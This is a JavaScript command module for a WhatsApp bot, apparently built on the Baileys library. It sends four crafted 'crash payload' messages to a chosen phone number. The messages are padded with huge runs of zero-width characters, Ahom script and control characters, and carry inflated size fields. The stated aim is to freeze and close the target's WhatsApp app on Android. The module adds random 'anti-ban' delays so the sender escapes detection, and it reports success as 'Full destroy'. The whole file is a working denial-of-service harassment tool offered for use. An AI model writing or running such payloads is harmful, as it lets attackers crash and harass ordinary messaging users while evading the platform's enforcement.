// ANDROID BUG - REAL CRASH PAYLOAD
// Anti-ban delay built in - 3-8s random between payloads

const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");

const delay = (ms) => new Promise((res) => setTimeout(res, ms));
const antiBanDelay = () => delay(Math.floor(Math.random() * 5000) + 3000);

function digits(value) {
  return String(value || "").split(":")[0].replace(/\D/g, "");
}

function normalizeTarget(value) {
  if (!value) return null;
  const target = String(value).trim();
  if (target.endsWith("@s.whatsapp.net") || target.endsWith("@lid")) return target;
  const number = digits(target);
  if (number.length < 7 || number.length > 18) return null;
  return `${number}@s.whatsapp.net`;
}

// PAYLOAD 1 - interactiveResponseMessage with Ahom script overload
function buildPayload1(target) {
  const heavy =
    "ANDROID_BUG:" +
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(30000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹𑜺𑜻𑜼𑜽𑜾𑜿".repeat(15000) +
    "\u0000\u0001\u0002\u0003\u0004\u0005\u0006\u0007".repeat(10000);

  return generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2
          },
          interactiveResponseMessage: {
            body: {
              text: "🤖💀 ANDROID BUG",
              formatType: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "galaxy_message",
              paramsJson: JSON.stringify({
                screen_0_TextInput_0: heavy,
                screen_0_TextInput_1: heavy,
                screen_1_TextInput_0: heavy,
                screen_1_TextInput_1: heavy,
                screen_2_Dropdown_0: heavy,
                screen_2_Dropdown_1: heavy,
                flow_token: heavy
              }),
              version: 3
            }
          }
        }
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 2 - orderMessage with control char crash
function buildPayload2(target) {
  const heavy =
    "BUG-GC-ORDER:" +
    "\u0000\u0001\u0002\u0003\u0004\u0005\u0006\u0007\u0008\u000E".repeat(15000) +
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(20000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹".repeat(10000);

  return generateWAMessageFromContent(
    target,
    {
      orderMessage: {
        itemCount: 999999999,
        status: 1,
        surface: 1,
        message: heavy,
        orderTitle: "🤖💀 ANDROID DESTROYER",
        sellerJid: target
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 3 - albumMessage with 50 heavy image cards
function buildPayload3(target) {
  const heavyImg = Buffer.from(
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(5000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹".repeat(3000)
  );

  const album = Array.from({ length: 50 }, () => ({
    imageMessage: {
      url: "https://mmg.whatsapp.net" + heavyImg.toString("latin1").substring(0, 2000),
      mimetype: "image/jpeg",
      caption: "🤖💀 ANDROID BUG",
      fileSha256: heavyImg.toString("base64").substring(0, 44),
      fileLength: "99999999999",
      height: 999999,
      width: 999999,
      mediaKey: heavyImg.toString("base64").substring(0, 32),
      fileEncSha256: heavyImg.toString("base64").substring(0, 44),
      directPath: heavyImg.toString("latin1").substring(0, 2000),
      mediaKeyTimestamp: "9999999999",
      jpegThumbnail: heavyImg
    }
  ));

  return generateWAMessageFromContent(
    target,
    {
      albumMessage: {
        album: album,
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        }
      }
    },
    { userJid: target }
  );
}

// PAYLOAD 4 - viewOnce heavy invisible chars
function buildPayload4(target) {
  const heavy =
    "\u200E\u200F\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(25000) +
    "\u200B\u200C\u200D\u2060\uFEFF".repeat(20000) +
    "𑜰𑜱𑜲𑜳𑜴𑜵𑜶𑜷𑜸𑜹𑜺𑜻𑜼𑜽𑜾𑜿".repeat(12000);

  return generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2
          },
          interactiveMessage: {
            header: {
              title: "🤖💀 ANDROID BUG",
              hasMediaAttachment: false
            },
            body: {
              text: heavy,
              formatType: "DEFAULT"
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "quick_reply",
                  buttonParamsJson: JSON.stringify({
                    display_text: heavy.substring(0, 500)
                  })
                },
                {
                  name: "cta_url",
                  buttonParamsJson: JSON.stringify({
                    display_text: "🤖💀 ANDROID CRASH",
                    url: "https://whatsapp.com" + heavy.substring(0, 2000)
                  })
                }
              ]
            }
          }
        }
      }
    },
    { userJid: target }
  );
}

module.exports = {
  name: "androidbug",
  aliases: ["abug", "android"],
  desc: "Android-specific crash bug - freezes and closes target app",
  category: "Owner",
  ownerOnly: true,

  execute: async ({ from, reply, sock, isOwner, m, args }) => {
    if (!isOwner)
      return reply("⛔ *Owners only!*");

    const contextInfo =
      m?.message?.extendedTextMessage?.contextInfo ||
      m?.message?.imageMessage?.contextInfo ||
      m?.message?.videoMessage?.contextInfo ||
      {};

    let target = normalizeTarget(
      contextInfo.participant ||
      contextInfo.participantAlt ||
      contextInfo.mentionedJid?.[0]
    );

    if (!target && args[0]) target = normalizeTarget(args[0]);

    if (!target) {
      return reply(
        "🤖💀 *ANDROID BUG*\n\n" +
        "Usage:\n" +
        ".androidbug @user\n" +
        ".androidbug 2348012345678\n" +
        "Reply to a message with .androidbug\n\n" +
        "⏳ Anti-ban delay: ON (3-8s between payloads)"
      );
    }

    const targetNumber = digits(target);
    const botNumber = digits(sock.user?.id);

    if (targetNumber === botNumber) {
      return reply("❌ Cannot bug the bot itself.");
    }

    await reply(
      `🤖💀 *ANDROID BUG STARTED*\n\n` +
      `🎯 Target: @${targetNumber}\n` +
      `📦 Payloads: 4 (interactive + order + album + viewOnce)\n` +
      `⏳ Anti-ban delay: 3-8s random\n\n` +
      `⚠️ *Sending now...*`,
      { mentions: [target] }
    );

    let sentCount = 0;
    let failedCount = 0;

    const payloads = [
      buildPayload1(target),
      buildPayload2(target),
      buildPayload3(target),
      buildPayload4(target)
    ];

    try {
      for (const payload of payloads) {
        try {
          await sock.relayMessage(
            target,
            payload.message,
            { messageId: payload.key.id }
          );
          sentCount++;
        } catch (e) {
          failedCount++;
          console.log("[ANDROID BUG] Payload failed:", e?.message);
        }

        if (payloads.indexOf(payload) < payloads.length - 1) {
          await antiBanDelay();
        }
      }

      let report =
        `┏━━━━━━━━━━━━━━━━━❍\n` +
        `┃ 🤖💀 *ANDROID BUG COMPLETE*\n` +
        `┗━━━━━━━━━━━━━━━━━❍\n` +
        `┃ 🎯 Target: @${targetNumber}\n` +
        `┃ 📦 Payloads sent: ${sentCount}/4}\n` +
        `┃ ❌ Failed: ${failedCount}\n` +
        `┗━━━━━━━━━━━━━━━━━❍`;

      if (sentCount === 0) {
        report += `\n┃ ❌ All payloads failed. Try again.`;
      } else if (sentCount < 4) {
        report += `\n┃ ⚠️ Partial success. Target partially bugged.`;
      } else {
        report += `\n┃ ✅ Full destroy. All 4 payloads landed.`;
      }

      report += `\n┗━━━━━━━━━━━━━━━━━❍`;

      await sock.sendMessage(from, {
        text: report,
        mentions: [target]
      });

    } catch (error) {
      console.log("[ANDROID BUG ERROR]", error);
      await reply(
        "⚠️ Bug failed midway.\n" +
        `📦 Sent: ${sentCount}/4}\n` +
        "❌ Error: " + (error?.message || "Unknown")
      );
    }
  }
};
